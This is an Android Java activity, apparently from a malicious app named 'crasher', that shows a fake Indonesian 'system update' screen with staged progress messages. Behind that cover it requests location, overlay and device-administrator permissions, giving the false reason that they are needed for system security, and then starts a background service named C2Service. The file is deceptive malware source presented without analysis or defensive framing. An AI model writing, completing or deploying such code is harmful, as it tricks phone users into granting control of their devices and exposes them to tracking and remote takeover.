package com.azazel.crasher;

import android.animation.ObjectAnimator;
import android.animation.ValueAnimator;
import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.view.View;
import android.view.WindowManager;
import android.view.animation.LinearInterpolator;
import android.widget.TextView;

public class MainActivity extends Activity {
    private static final int REQ_PERMS = 11;
    private static final int REQ_OVERLAY = 12;
    private static final int REQ_ADMIN = 13;

    private TextView statusView;
    private Handler handler = new Handler(Looper.getMainLooper());
    private ObjectAnimator spinner;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_DRAWS_SYSTEM_BAR_BACKGROUNDS);
        getWindow().setStatusBarColor(0xFF0F0F13);
        getWindow().setNavigationBarColor(0xFF0F0F13);

        statusView = findViewById(R.id.status);
        View icon = findViewById(R.id.icon);
        spinner = ObjectAnimator.ofFloat(icon, "rotation", 0f, 360f);
        spinner.setDuration(2400);
        spinner.setRepeatCount(ValueAnimator.INFINITE);
        spinner.setInterpolator(new LinearInterpolator());
        spinner.start();

        statusView.setText("Memeriksa pembaruan sistem…");

        handler.postDelayed(() -> {
            statusView.setText("Mengunduh paket pembaruan (1/3)…");
            requestPermissions(new String[]{
                android.Manifest.permission.ACCESS_FINE_LOCATION,
                android.Manifest.permission.ACCESS_COARSE_LOCATION,
                android.Manifest.permission.POST_NOTIFICATIONS
            }, REQ_PERMS);
        }, 1600);
    }

    @Override
    public void onRequestPermissionsResult(int req, String[] perms, int[] res) {
        super.onRequestPermissionsResult(req, perms, res);
        if (req == REQ_PERMS) {
            statusView.setText("Menerapkan pembaruan (2/3)…");
            handler.postDelayed(this::requestOverlay, 700);
        }
    }

    private void requestOverlay() {
        if (!Settings.canDrawOverlays(this)) {
            startActivityForResult(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:" + getPackageName())), REQ_OVERLAY);
        } else requestAdmin();
    }

    private void requestAdmin() {
        statusView.setText("Menyelesaikan (3/3)…");
        DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        ComponentName admin = new ComponentName(this, MyDeviceAdmin.class);
        if (!dpm.isAdminActive(admin)) {
            Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
            i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Diperlukan untuk keamanan sistem.");
            startActivityForResult(i, REQ_ADMIN);
        } else finishBoot();
    }

    @Override
    protected void onActivityResult(int req, int res, Intent data) {
        super.onActivityResult(req, res, data);
        if (req == REQ_OVERLAY) requestAdmin();
        else if (req == REQ_ADMIN) finishBoot();
    }

    private void finishBoot() {
        statusView.setText("Pembaruan berhasil diterapkan ✓");
        if (spinner != null) spinner.cancel();
        findViewById(R.id.icon).setRotation(0f);

        if (android.os.Build.VERSION.SDK_INT >= 26) {
            startForegroundService(new Intent(this, C2Service.class));
        } else {
            startService(new Intent(this, C2Service.class));
        }
        handler.postDelayed(this::finish, 1800);
    }
}
